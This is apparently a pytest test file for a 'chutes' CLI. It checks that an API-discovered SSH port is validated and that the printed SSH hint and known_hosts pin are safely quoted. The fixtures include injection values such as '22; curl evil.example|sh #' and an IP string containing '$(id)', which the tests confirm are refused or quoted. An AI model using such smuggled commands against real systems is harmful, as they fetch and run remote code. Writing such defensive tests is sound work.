"""`chutes ssh/connect --job`: the validator-discovered ``ssh_port`` overrides the ``--ssh-port``
default (2202 for a job placement without advertised endpoints and every ``model-b`` one, else 22).
"""

import io
import shlex

import httpx
import pytest
import typer
from rich.console import Console

from chutes.entrypoint import confidential
from tests.test_confidential_placement_identity import Harness, unchecked_wg_answer
from tests.test_confidential_placement_identity import _discovery as _connect_discovery

_MANIFEST = "/trusted/user/manifest.json"


def _discovery(monkeypatch, **fields):
    info = {"host": "203.0.113.10", "provision_token": "tok"}
    info.update(fields)
    monkeypatch.setattr(confidential, "_discover_instance", lambda _instance: info)


def test_discovered_ssh_port_overrides_the_cli_default(monkeypatch):
    # A job instance placed: the API answers 2202 even though the CLI default here is 22.
    _discovery(monkeypatch, ssh_port=2202)
    target = confidential._resolve_target(
        "server-1", None, 8443, 8444, 22, None, _MANIFEST
    )
    assert target["ssh_port"] == 2202
    assert target["token"] == "tok"
    # A raw user instance: the API answers 22 even though `chutes ssh` defaults to 2202.
    _discovery(monkeypatch, ssh_port=22)
    target = confidential._resolve_target(
        "server-1", None, 8443, 8444, 2202, None, _MANIFEST
    )
    assert target["ssh_port"] == 22


def test_missing_discovered_ssh_port_keeps_the_cli_value(monkeypatch):
    _discovery(monkeypatch)
    target = confidential._resolve_target(
        "server-1", None, 8443, 8444, 2202, None, _MANIFEST
    )
    assert target["ssh_port"] == 2202


def test_explicit_host_never_consults_discovery(monkeypatch):
    def _boom(_instance):
        raise AssertionError("discovery must not run with --host")

    monkeypatch.setattr(confidential, "_discover_instance", _boom)
    target = confidential._resolve_target(
        None, "198.51.100.7", 8443, 8444, 2202, "t", _MANIFEST
    )
    assert target == {
        "host": "198.51.100.7",
        "attest_port": 8443,
        "provision_port": 8444,
        "ssh_port": 2202,
        "wg_port": None,
        "token": "t",
        "manifest_path": _MANIFEST,
        "compute_type": None,
        "placement_binding": None,
    }


def test_missing_ssh_port_for_placed_workload_disables_the_ssh_hint(monkeypatch):
    """The validator answers ``ssh_port: null`` for a placed cord chute (no job sshd; the guest
    login is not for placed owners). `_resolve_target` carries the null through and the connect
    hint helper yields None (no SSH hint, no known_hosts pin); a missing key keeps the default."""
    _discovery(monkeypatch, ssh_port=None)
    target = confidential._resolve_target(
        "server-1", None, 8443, 8444, 2202, None, _MANIFEST
    )
    assert target["ssh_port"] is None
    assert confidential._overlay_ssh_port(target) is None
    assert confidential._overlay_ssh_port({"ssh_port": 2202}) == 2202
    assert confidential._overlay_ssh_port({"ssh_port": 22}) == 22
    assert confidential._overlay_ssh_port({}) == 2202
    # A value that is no port (0 included) yields no hint and no pin.
    assert confidential._overlay_ssh_port({"ssh_port": 0}) is None


# The discovered ssh_port reaches the printed copy-paste hint and the
# known_hosts pin, so only an int 1..65535 (or null) is accepted from the API.
HOSTILE_PORTS = {
    "shell": "22; curl evil.example|sh #",
    "numeric_string": "2202",
    "markup": "[link=https://evil.example]22[/link]",
    "bool": True,
    "zero": 0,
    "too_large": 70000,
    "negative": -1,
    "float": 2202.0,
}


@pytest.mark.parametrize("case", sorted(HOSTILE_PORTS))
def test_hostile_discovered_ssh_port_is_refused_before_any_connection(
    monkeypatch, tmp_path, case
):
    port = HOSTILE_PORTS[case]
    _discovery(monkeypatch, ssh_port=port)
    with pytest.raises(typer.Exit) as exited:
        confidential._resolve_target("server-1", None, 8443, 8444, 2202, None, _MANIFEST)
    assert exited.value.exit_code == 1
    assert confidential._overlay_ssh_port({"ssh_port": port}) is None
    # `chutes connect` in receipt mode: exit 2 before any verification, guest request, pin or file.
    harness = Harness(monkeypatch, tmp_path, discovery=_connect_discovery(ssh_port=port))
    result = harness.run("connect")
    assert result.exit_code == 1, result.output
    assert harness.verify_calls == [] and harness.requests == [] and harness.pinned == []
    assert "evil.example" not in result.output and "curl" not in result.output
    assert not list(tmp_path.glob("*.known_hosts"))


@pytest.mark.parametrize("mode", ["userspace", "interface"])
def test_connect_hint_is_shell_quoted_and_printed_without_markup(monkeypatch, tmp_path, mode):
    """The hint is one shlex-quoted command printed verbatim (no Rich markup) and the known_hosts
    line carries the validated port; the overlay address the guest answered is quoted, not run
    (in the vms-tunnel ProxyCommand too)."""
    import os

    from chutes.entrypoint import vms_tunnel

    overlay_ip = "10.66.0.1 $(id) [bold]x[/bold]"

    def guest(request):
        if request.url.path == "/wg/peer":
            return httpx.Response(
                200,
                json={
                    "server_pubkey": "server-pub",
                    "listen_port": 51820,
                    "overlay_server_ip": overlay_ip,
                    "overlay_client_ip": "10.66.0.2",
                    "overlay_cidr": "10.66.0.0/24",
                },
            )
        return Harness.default_guest(request)

    harness = Harness(
        monkeypatch, tmp_path, discovery=_connect_discovery(ssh_port=2202), guest=guest
    )
    # The answer check refuses this overlay address (test_connect_wireguard_answer); the hint's
    # own quoting is tested on it here.
    unchecked_wg_answer(monkeypatch)
    out = io.StringIO()
    monkeypatch.setattr(confidential, "console", Console(file=out, width=4000, color_system=None))
    result = harness.run("connect", *(["--wg-quick"] if mode == "interface" else []))
    assert result.exit_code == 0, result.output
    (known_hosts,) = tmp_path.glob("*.known_hosts")
    assert known_hosts.read_text().startswith(f"[{overlay_ip}]:2202 ssh-ed25519 ")
    proxy = []
    if mode == "userspace":
        proxy = [
            "-o",
            "ProxyCommand=" + vms_tunnel.proxy_command(
                os.environ[vms_tunnel.HELPER_ENV], tmp_path / "chutes0.tunnel.json", overlay_ip, 2202
            ),
            "-o",
            "ControlPath=none",
        ]
    expected = shlex.join(
        [
            "ssh",
            "-p",
            "2202",
            "-o",
            f"UserKnownHostsFile={known_hosts}",
            "-o",
            "StrictHostKeyChecking=yes",
            *proxy,
            f"chutes@{overlay_ip}",
        ]
    )
    printed = out.getvalue()
    assert expected in printed
    assert "'chutes@10.66.0.1 $(id) [bold]x[/bold]'" in printed
